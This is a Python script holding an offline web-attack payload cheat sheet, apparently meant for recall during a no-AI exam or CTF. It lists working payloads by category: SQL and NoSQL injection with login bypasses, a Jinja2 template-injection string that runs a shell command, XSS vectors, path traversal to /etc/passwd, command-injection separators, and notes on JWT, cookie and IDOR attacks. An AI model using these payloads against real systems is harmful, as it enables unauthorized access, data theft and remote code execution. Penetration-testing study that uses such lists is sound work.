#!/usr/bin/env python3
"""Offline payload cheat-sheet. Import PAYLOADS, or: python3 payloads.py sqli

No network. Just recall under pressure in a no-AI final. Context decides which
line fits; these are starting points, not a spray list.
"""
import sys

PAYLOADS = {
    "sqli": [
        "'",                       # break the quote: error or changed response => injectable
        "' OR '1'='1",
        "' OR 1=1-- -",
        "admin'-- -",              # login bypass, comment out password check
        "' UNION SELECT NULL-- -", # add NULLs until column count matches
        "' ORDER BY 1-- -",        # bump number until it errors => column count
        "1' AND SLEEP(5)-- -",     # time-based blind (MySQL)
        "1'||pg_sleep(5)-- -",     # time-based blind (Postgres)
    ],
    "sqli-oracle": [
        "' UNION SELECT NULL FROM dual-- -",
        "' AND 1=1-- -",
        "'||(SELECT '')||'",
    ],
    "ssti": [
        "{{7*7}}",                 # Jinja2/Twig -> 49 means template eval
        "${7*7}",                  # Java EL / Freemarker / Thymeleaf
        "#{7*7}",                  # Ruby ERB-ish / some EL
        "<%= 7*7 %>",              # ERB
        "{{7*'7'}}",               # 7777777 => Jinja2, 49 => Twig (fingerprint)
        "{{config}}",              # Flask: dump config / SECRET_KEY
        "{{''.__class__.__mro__[1].__subclasses__()}}",  # Jinja2 RCE primitive
        "{{request.application.__globals__.__builtins__.__import__('os').popen('id').read()}}",
    ],
    "xss": [
        "<script>alert(1)</script>",
        "\"><svg onload=alert(1)>",
        "'-alert(1)-'",            # inside JS string context
        "javascript:alert(1)",     # href/src context
        "<img src=x onerror=alert(1)>",
    ],
    "lfi": [
        "../../../../etc/passwd",
        "....//....//etc/passwd",  # filter bypass (strip-once)
        "/etc/passwd%00",          # null byte (old PHP)
        "php://filter/convert.base64-encode/resource=index.php",
        "..%2f..%2f..%2fetc%2fpasswd",
    ],
    "cmdi": [
        "; id",
        "| id",
        "`id`",
        "$(id)",
        "& ping -c1 127.0.0.1",
        "\n id",
    ],
    "nosqli": [
        '{"$gt":""}',              # auth bypass in JSON body
        '{"$ne":null}',
        "username[$ne]=x&password[$ne]=x",  # form-encoded
        "';return true;var x='",   # JS injection in $where
    ],
    "idor": [
        "# Change the id/uuid in URL, body, cookie, or hidden field.",
        "# Try: sequential ints, your-id +/-1, other role's id, leaked ids.",
        "# Try method swap (GET->POST), and param you don't normally send: ?id=2&admin=true",
        "# Try trailing format: /api/user/2 vs /api/user/2.json vs /api/user/2/",
    ],
    "auth": [
        "# JWT: alg=none (strip sig), or weak HS256 secret (crack with hashcat -m 16500).",
        "# JWT: swap kid, confuse RS256->HS256 using public key as HMAC secret.",
        "# Cookies: flip role=user->admin, decode base64/flask session (see jwtcookie.py).",
        "# Password reset: host-header poisoning, reuse/guess token, no-rate-limit brute.",
    ],
}


def _selftest():
    assert PAYLOADS, "empty"
    for k, v in PAYLOADS.items():
        assert v, f"{k} empty"
        assert all(isinstance(x, str) for x in v), k
    assert "{{7*7}}" in PAYLOADS["ssti"]
    print("payloads selftest OK:", len(PAYLOADS), "categories")


def main(argv):
    if not argv or argv[0] in ("-h", "--help"):
        print("categories:", ", ".join(PAYLOADS))
        print("usage: python3 payloads.py <category> | --selftest")
        return
    if argv[0] == "--selftest":
        _selftest()
        return
    cat = argv[0]
    if cat not in PAYLOADS:
        print(f"no such category: {cat}", file=sys.stderr)
        print("have:", ", ".join(PAYLOADS), file=sys.stderr)
        sys.exit(2)
    for line in PAYLOADS[cat]:
        print(line)


if __name__ == "__main__":
    main(sys.argv[1:])
